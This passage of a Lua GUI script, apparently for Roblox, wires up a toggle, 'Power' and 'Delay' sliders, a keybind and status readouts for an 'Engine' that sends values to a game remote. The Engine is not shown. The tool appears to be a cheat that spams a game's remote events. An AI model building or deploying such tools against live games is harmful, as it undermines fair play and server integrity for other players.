        local envelope=.35+.65*math.sin(math.pi*i/28)
        local wave=math.sin(phase+i*.58)*.73+math.sin(phase*.6-i*.37)*.27
        local size=3+amplitude*2*envelope*math.abs(wave)
        b.Size=pt(2.9,math.round(size))
    end
end
local function visualize(on)
    visual.enabled=on
    local c=on and rgb(11,39,42) or white
    actionPaint.Color=on and palette({rgb(42,202,176),rgb(120,255,214),rgb(46,212,190)})
        or palette({rgb(103,56,216),rgb(144,83,254),rgb(122,64,237)})
    actionEdge.Color=on and mint or rgb(191,155,255)
    caption.Text=on and "Deactivate" or "Activate"
    caption.TextColor3=c
    caption.Position=pt(106,0)
    glyph.Position=pt(on and 93 or 105,15)
    for _,part in ipairs(iconParts) do part.BackgroundColor3=c end
    for n,b in ipairs(bars) do
        local bright=.43+.42*math.sin(n*.46)^2
        b.BackgroundColor3=(on and rgb(12,117,127) or rgb(92,42,186)):Lerp(on and mint or lilac,bright)
    end
    status.Text=on and "ON" or "OFF"
    status.TextColor3=on and mint or muted
    switchMini(on,mint)
    drawWave()
    -- enlace con el motor: la interfaz manda, el motor envía
    if on then
        pushValues()
        Engine.start()
    else
        Engine.stop()
    end
end
local function choose(k)
    visual.key=k
    showPrefs()
    open("main")
end
for letter,b in pairs(keyButtons) do
    local code=Enum.KeyCode[letter]
    b.Activated:Connect(function() choose(code) end)
end

local edit,draft,minimum,maximum,stepSize="power",0,0,10,.1
local function setDraft(n)
    draft=math.clamp(math.round(n/stepSize)*stepSize,minimum,maximum)
    entry.Text=string.format(edit=="power" and "%.1f" or "%.3f",draft)
    local px=math.round(314*(draft-minimum)/(maximum-minimum))
    fill.Size=pt(px,5)
    thumb.Position=pt(px-7.5,-5)
end
local function startEdit(field)
    edit=field
    local strength=edit=="power"
    fieldTitle.Text=strength and "Power" or "Delay"
    fieldNote.Text=strength and "Altura de la onda" or "Ritmo de la onda"
    minimum,maximum,stepSize=strength and 0 or .01,strength and 10 or 1,strength and .1 or .001
    lower.Text,upper.Text=strength and "0" or "0.010",strength and "10" or "1.000"
    setDraft(visual[field])
    open("numeric")
end
local function commitText()
    local value=tonumber((entry.Text:gsub(",",".")))
    if not value or value~=value or math.abs(value)==math.huge then value=draft end
    setDraft(math.clamp(value,minimum,maximum))
end
entry.Focused:Connect(function() entryStroke.Color=lilac end)
entry.FocusLost:Connect(function()
    entryStroke.Color=rgb(104,77,153)
    commitText()
end)
local function slideTo(px)
    local fraction=math.clamp((px-track.AbsolutePosition.X)/math.max(1,track.AbsoluteSize.X),0,1)
    setDraft(minimum+fraction*(maximum-minimum))
end
slider.InputBegan:Connect(function(i)
    if pointer(i) and not drag then
        if entry:IsFocused() then entry:ReleaseFocus() end
        slide=i
        slideTo(i.Position.X)
    end
end)
connect(Input.InputChanged,function(i)
    if slide and moves(slide,i) then slideTo(i.Position.X)
    elseif drag and moves(drag.input,i) then
        if drag.fx>0 then posX=math.clamp(drag.x+(i.Position.X-drag.start.X)/drag.fx,0,1) end
        if drag.fy>0 then posY=math.clamp(drag.y+(i.Position.Y-drag.start.Y)/drag.fy,0,1) end
        layout()
    end
end)
connect(Input.InputEnded,function(i)
    if slide==i or (slide and slide.UserInputType==Enum.UserInputType.MouseButton1 and i.UserInputType==Enum.UserInputType.MouseButton1) then slide=nil end
    if drag and (drag.input==i or (drag.input.UserInputType==Enum.UserInputType.MouseButton1 and i.UserInputType==Enum.UserInputType.MouseButton1)) then drag=nil end
end)
connect(Input.WindowFocusReleased,function() drag,slide=nil,nil end)
connect(Input.InputBegan,function(i,processed)
    if processed or Input:GetFocusedTextBox() or i.UserInputType~=Enum.UserInputType.Keyboard then return end
    if i.KeyCode==Enum.KeyCode.Escape and visual.page~="main" then open("main")
    elseif visual.page=="keys" and keyButtons[i.KeyCode.Name] then choose(i.KeyCode)
    elseif visual.page=="main" and i.KeyCode==visual.key then visualize(not visual.enabled) end
end)

for _,b in ipairs({activate,miniButton}) do b.Activated:Connect(function() visualize(not visual.enabled) end) end
lock.Activated:Connect(function() drag=nil visual.locked=not visual.locked paintLock() end)
fold.Activated:Connect(function() setMini(true) end)
unfold.Activated:Connect(function() setMini(false) end)
adjust.Activated:Connect(function() open(visual.page=="settings" and "main" or "settings") end)
power.Activated:Connect(function() startEdit("power") end)
delay.Activated:Connect(function() startEdit("delay") end)
bind.Activated:Connect(function() open("keys") end)
sub.Activated:Connect(function() setDraft(draft-stepSize) end)
add.Activated:Connect(function() setDraft(draft+stepSize) end)
applyValue.Activated:Connect(function()
    commitText()
    visual[edit]=draft
    pushValues()
    showPrefs()
    drawWave()
    open("main")
end)
for _,b in ipairs({cancelKeys,cancelValue,done}) do b.Activated:Connect(function() open("main") end) end
local function zoomBy(n)
    visual.zoom=math.clamp(visual.zoom+n,.75,1.25)
    showPrefs()
    layout()
end
smaller.Activated:Connect(function() zoomBy(-.05) end)
bigger.Activated:Connect(function() zoomBy(.05) end)
motion.Activated:Connect(function() visual.motion=not visual.motion showPrefs() end)
local function defaults()
    posX,posY=1,0
    visual.power,visual.delay,visual.key=4.2,.151,Enum.KeyCode.F
    visual.zoom,visual.motion,visual.locked=1,true,false
    pushValues()
    visualize(false)
    paintLock()
    showPrefs()
    setMini(false)
end
reset.Activated:Connect(defaults)
defaults()

-- Vigila el motor usando las piezas que ya existen: la cápsula pasa a "NO RM" si el
-- remote no aparece o si los envíos fallan. Vuelve a ON al recuperarse.
task.spawn(function()
    local last
    while gui.Parent do
        local err = Engine.lastError
        if err == "no remote" and (os.clock() - Engine.startedAt) < 5 then err = nil end
        if err ~= last then
            last = err
            if err then
                status.Text = "NO RM"
                status.TextColor3 = rgb(255,132,132)
            elseif visual.enabled then
                status.Text = "ON"
                status.TextColor3 = mint
            else
                status.Text = "OFF"
                status.TextColor3 = muted
            end
        end
        task.wait(0.25)
    end
end)

local elapsed,frames,waveTime=0,0,0
connect(Run.RenderStepped,function(dt)
    frames+=1
    elapsed+=dt
    if elapsed>=.65 then
        if not visual.compact then
            fps.Text=string.format("%d FPS",math.round(frames/elapsed))
            local ok,n=pcall(function() return player:GetNetworkPing() end)
            ping.Text=ok and type(n)=="number" and n>0 and string.format("%d ms",math.round(n*1000)) or "-- ms"
        end
        frames,elapsed=0,0
    end
    if not visual.motion or visual.compact or visual.page~="main" then return end
    waveTime+=dt
    if waveTime>=1/30 then
        phase=(phase+waveTime*(visual.enabled and (1.1+1/(.1+visual.delay)) or 1.65))%(10*math.pi)
        waveTime=0
        drawWave()
    end
end)
